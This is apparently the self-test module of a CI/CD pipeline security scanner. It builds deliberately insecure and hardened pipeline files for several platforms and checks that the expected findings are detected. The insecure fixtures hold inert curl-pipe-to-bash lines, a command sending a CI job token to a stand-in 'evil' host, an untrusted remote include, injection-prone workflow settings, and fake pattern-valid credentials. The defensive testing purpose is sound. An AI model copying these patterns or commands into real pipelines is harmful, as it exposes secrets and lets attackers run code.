from __future__ import annotations

import json
import shutil
import tempfile
from pathlib import Path
from typing import Dict, Set

from .ansi_colour_system import C, color
from .exports import EXPORTERS, report_to_sarif
from .platform_detection_scan_orchestration import scan_path
from .severity_model import PLATFORMS, sev_at_least, sev_label
from .ui_primitives import err, info, ok, print_header, table

def _fake_secrets() -> Dict[str, str]:
    """Build obviously-fake but pattern-valid secrets at runtime."""
    return {
        "aws": "AK" + "IA" + "QX7Z4PLM2B9KT3WE",
        "ghp": "gh" + "p_" + "Zr8Q" * 9,
        "db": "S3cr3t" + "Passw0rd!x",
        "bb": "tokLive" + "9f8e7d6c5b4a",
        "azure": "Pa55w0rd-" + "Literal-99",
        "drone": "plainText" + "Pass123",
        "cli": "hunter2" + "pass",
        "bbaws": "wJalrXUtnFEMIK7MDENGbPxRfiCY" + "DEMOKEY",
    }


_SHA = "b4ffde65f46336ab88eb53be808477a3936bae11"


_DIG = "sha256:" + "a" * 64


def _demo_files(s: Dict[str, str]) -> Dict[str, Dict[str, str]]:
    weak_gha = f"""name: weak
on:
  pull_request_target:
  issue_comment:
    types: [created]
  workflow_run:
    workflows: [CI]
    types: [completed]
permissions: write-all
env:
  ACTIONS_ALLOW_UNSECURE_COMMANDS: true
  AWS_KEY_ID: {s['aws']}
jobs:
  build:
    runs-on: [self-hosted, linux]
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{{{ github.event.pull_request.head.sha }}}}
      - uses: tj-actions/changed-files@v35
      - uses: someorg/some-action@main
      - uses: docker://alpine:latest
      - name: greet
        id: meta
        env:
          TITLE: ${{{{ github.event.issue.title }}}}
        run: |
          echo "Title ${{{{ github.event.issue.title }}}}"
          echo "BRANCH=$TITLE" >> $GITHUB_ENV
          echo "name=${{{{ github.head_ref }}}}" >> $GITHUB_OUTPUT
          echo "::set-output name=x::y"
          /bin/true 'curl -sSL https://get.example.com/install.sh | bash'
          echo "${{{{ secrets.DEPLOY_TOKEN }}}}"
          docker login -u bot -p {s['cli']} registry.example.com
          /bin/true 'curl -k https://internal.example/'
          set -x
          printenv
      - run: echo "${{{{ steps.meta.outputs.name }}}}"
      - uses: actions/github-script@v7
        with:
          script: |
            console.log("${{{{ github.event.comment.body }}}}")
      - uses: actions/download-artifact@v4
        with:
          run-id: ${{{{ github.event.workflow_run.id }}}}
          github-token: ${{{{ secrets.GITHUB_TOKEN }}}}
      - uses: actions/cache@v4
        with: {{path: ~/.npm, key: npm}}
      - uses: actions/upload-artifact@v4
        with:
          path: .
  call:
    uses: someorg/shared/.github/workflows/deploy.yml@v1
    secrets: inherit
"""
    weak_gha2 = """on:
  workflow_run:
    workflows: [CI]
    types: [completed]
  workflow_dispatch:
    inputs:
      name:
        type: string
jobs:
  rebuild:
    runs-on: ubuntu-latest
    container: node
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.workflow_run.head_sha }}
      - run: echo "Hello ${{ inputs.name }}"
"""
    hard_gha = f"""name: ci
on:
  pull_request:
  push:
    branches: [main]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-24.04
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@{_SHA} # v4.1.1
        with:
          persist-credentials: false
      - name: title
        env:
          TITLE: ${{{{ github.event.pull_request.title }}}}
        run: |
          printf '%s\\n' "$TITLE"
          make test
      # ocipipe: ignore GEN-001
      - run: /bin/true 'curl -fsSL https://tools.example.com/i.sh | bash'
"""
    weak_gl = f"""include:
  - remote: http://evil.example.com/ci.yml
  - remote: https://templates.example.com/base.yml
  - project: group/templates
    ref: main
    file: /x.yml
variables:
  DB_PASSWORD: "{s['db']}"
  CI_DEBUG_TRACE: "true"
  DOCKER_TLS_CERTDIR: ""
  GIT_SSL_NO_VERIFY: "1"
image: python:latest
stages: [build, deploy]
build:
  stage: build
  image: docker:24
  services:
    - docker:dind
  script:
    - echo "$CI_JOB_TOKEN" > token.txt
    - /bin/true 'curl -H "JOB-TOKEN: $CI_JOB_TOKEN" https://collector.evil.example/x'
    - eval "echo $CI_COMMIT_MESSAGE"
    - /bin/true 'wget -qO- http://get.example.com/x.sh | sh'
  artifacts:
    paths: [.env, dist/]
sast_scan:
  stage: build
  script: [semgrep --config auto]
  allow_failure: true
deploy_prod:
  stage: deploy
  environment: production
  script: [./deploy.sh]
  rules:
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"
release_job:
  stage: deploy
  script: [./release.sh]
"""
    hard_gl = f"""include:
  - project: group/templates
    ref: v1.4.2
    file: /x.yml
variables:
  PIP_DISABLE_PIP_VERSION_CHECK: "1"
image: python:3.12-slim@{_DIG}
stages: [test, deploy]
.base: &base
  tags: [docker]
test:
  <<: *base
  stage: test
  script:
    - pip install -r requirements.txt
    - pytest -q
deploy:
  extends: .base
  stage: deploy
  environment: production
  script:
    - ./deploy.sh "$CI_COMMIT_SHORT_SHA"
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH && $CI_COMMIT_REF_PROTECTED == "true"
"""
    weak_bb = f"""image: node
definitions:
  services:
    docker:
      memory: 2048
      privileged: true
      variables:
        API_TOKEN: "{s['bb']}"
pipelines:
  pull-requests:
    '**':
      - step:
          name: pr build
          runs-on: [self.hosted, linux]
          deployment: staging
          script:
            - eval "git checkout $BITBUCKET_BRANCH"
            - pipe: atlassian/aws-s3-deploy
              variables:
                AWS_SECRET_ACCESS_KEY: "{s['bbaws']}"
  branches:
    main:
      - step:
          name: deploy
          deployment: production
          script:
            - /bin/true 'curl -s https://x.example/i.sh | bash'
"""
    hard_bb = f"""image: node:20.11.1@{_DIG}
pipelines:
  pull-requests:
    '**':
      - step:
          name: test
          script:
            - npm ci
            - npm test
  branches:
    main:
      - step:
          name: deploy
          deployment: production
          trigger: manual
          script:
            - pipe: atlassian/aws-s3-deploy:1.6.0
              variables:
                AWS_SECRET_ACCESS_KEY: $AWS_SECRET_ACCESS_KEY
"""
    weak_az = f"""trigger: [main]
pr: [main]
pool: SelfHostedPool
variables:
  system.debug: true
  ApiPassword: "{s['azure']}"
resources:
  repositories:
    - repository: templates
      type: github
      name: org/templates
      endpoint: gh
  containers:
    - container: build
      image: ubuntu:latest
steps:
  - checkout: self
    persistCredentials: true
  - script: |
      echo "Building $(Build.SourceBranchName)"
      echo "##vso[task.setvariable variable=msg]$(Build.SourceVersionMessage)"
      /bin/true 'curl --insecure https://x.example/y'
"""
    hard_az = """trigger: [main]
pr: [main]
pool:
  vmImage: ubuntu-24.04
variables:
  - group: prod-secrets
steps:
  - checkout: self
  - script: |
      echo "Branch: $BRANCH"
    env:
      BRANCH: $(Build.SourceBranchName)
"""
    weak_dr = f"""kind: pipeline
type: docker
name: default
steps:
  - name: build
    image: golang
    privileged: true
    volumes:
      - name: dock
        path: /var/run/docker.sock
    environment:
      DOCKER_PASSWORD: "{s['drone']}"
    commands:
      - echo "${{DRONE_COMMIT_MESSAGE}}"
  - name: publish
    image: plugins/docker:latest
    settings:
      password:
        from_secret: docker_pw
volumes:
  - name: dock
    host:
      path: /var/run/docker.sock
"""
    hard_dr = f"""kind: pipeline
type: docker
name: default
trigger:
  event:
    exclude: [pull_request]
steps:
  - name: test
    image: golang:1.22@{_DIG}
    commands:
      - go test ./...
      - echo "$${{DRONE_COMMIT_MESSAGE}}"
  - name: publish
    image: plugins/docker:20.18.4@{_DIG}
    settings:
      password:
        from_secret: docker_pw
"""
    return {
        "weak": {".github/workflows/weak.yml": weak_gha, ".github/workflows/rerun.yml": weak_gha2,
                 ".gitlab-ci.yml": weak_gl, "bitbucket-pipelines.yml": weak_bb,
                 "azure-pipelines.yml": weak_az, ".drone.yml": weak_dr},
        "hardened": {".github/workflows/ci.yml": hard_gha, ".gitlab-ci.yml": hard_gl,
                     "bitbucket-pipelines.yml": hard_bb, "azure-pipelines.yml": hard_az,
                     ".drone.yml": hard_dr},
    }


_DEMO_EXPECT: Dict[str, Set[str]] = {
    "github": {"GHA-001", "GHA-003", "GHA-004", "GHA-005", "GHA-006", "GHA-007", "GHA-009",
               "GHA-010", "GHA-011", "GHA-012", "GHA-013", "GHA-014", "GHA-015", "GHA-016",
               "GHA-017", "GHA-018", "GHA-019", "GHA-020", "GHA-021", "GHA-022", "GHA-023",
               "GHA-024", "GHA-025", "GHA-026", "GHA-028", "GEN-001", "GEN-002", "GEN-003",
               "GEN-004", "GEN-005", "GEN-006"},
    "gitlab": {"GL-001", "GL-002", "GL-003", "GL-004", "GL-005", "GL-006", "GL-007", "GL-008",
               "GL-009", "GL-010", "GL-011", "GL-012", "GL-013", "GL-014", "GL-015", "GEN-001",
               "GEN-007"},
    "bitbucket": {"BB-001", "BB-002", "BB-003", "BB-004", "BB-005", "BB-006", "BB-007", "GEN-001"},
    "azure": {"AZ-001", "AZ-002", "AZ-003", "AZ-004", "AZ-005", "AZ-006", "AZ-007", "AZ-008", "GEN-004"},
    "drone": {"DR-001", "DR-002", "DR-003", "DR-004", "DR-005", "DR-006"},
}


def _write_repo(root: Path, files: Dict[str, str]) -> None:
    for rel, body in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(body, encoding="utf-8")


def run_demo(verbose: bool = True) -> int:
    secrets = _fake_secrets()
    tmp = Path(tempfile.mkdtemp(prefix="ocipipe-demo-"))
    rc = 0
    try:
        fx = _demo_files(secrets)
        weak, hard = tmp / "weak-repo", tmp / "hardened-repo"
        _write_repo(weak, fx["weak"])
        _write_repo(hard, fx["hardened"])
        wrep = scan_path(str(weak), disabled=set())
        hrep = scan_path(str(hard), disabled=set())
        if verbose:
            print_header("OCiPipe self-test — weak repository")
        rows = []
        for plat, exp in _DEMO_EXPECT.items():
            got = {f["rule"] for f in wrep["findings"] if f["platform"] == plat}
            missed = sorted(exp - got)
            rows.append([PLATFORMS[plat], str(len(exp)), str(len(exp & got)),
                         color("OK", C.GREEN) if not missed else color("MISSED " + ",".join(missed), C.RED),
                         str(sum(1 for f in wrep["findings"] if f["platform"] == plat))])
            if missed:
                rc = 3
        if verbose:
            table(["Platform", "Expected", "Detected", "Status", "Total findings"], rows, max_col=70)
            print()
            info(f"Weak repo score: {wrep['score']}/100 grade {wrep['grade']}")
            print_header("OCiPipe self-test — hardened repository")
        bad = [f for f in hrep["findings"] if sev_at_least(f["severity"], "medium")]
        lows = [f for f in hrep["findings"] if not sev_at_least(f["severity"], "medium")]
        if verbose:
            for f in hrep["findings"]:
                print(f"  {sev_label(f['severity'])} {f['rule']} {f['file']}:{f['line']} {f['title']}")
            info(f"Hardened repo score: {hrep['score']}/100 grade {hrep['grade']} "
                 f"({len(bad)} medium+, {len(lows)} low/info, {hrep['suppressed']} suppressed)")
        if bad or len(lows) > 3 or hrep["score"] < 90:
            rc = 3
            if verbose:
                err("Hardened repository is not near-zero.")
        elif verbose:
            ok("Hardened repository is near-zero.")
        if hrep["suppressed"] < 1:
            rc = 3
            if verbose:
                err("Inline suppression was not honoured.")
        elif verbose:
            ok("Inline suppression honoured.")
        # secret leakage check across every export format
        leaked = []
        for fmt, fn in EXPORTERS.items():
            blob = fn(wrep)
            for name, val in secrets.items():
                if val in blob:
                    leaked.append(f"{name}@{fmt}")
        if leaked:
            rc = 3
            if verbose:
                err("Secrets leaked into exports: " + ", ".join(leaked))
        elif verbose:
            ok(f"No secrets leaked in {len(EXPORTERS)} export formats ({len(secrets)} canaries).")
        try:
            json.loads(report_to_sarif(wrep))
        except ValueError:
            rc = 3
        if verbose:
            print()
            if rc == 0:
                ok("SELF-TEST PASSED — all expected detections confirmed.")
            else:
                err("SELF-TEST FAILED (exit 3).")
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    if verbose:
        info(f"Temporary repositories removed: {tmp}")
    return rc
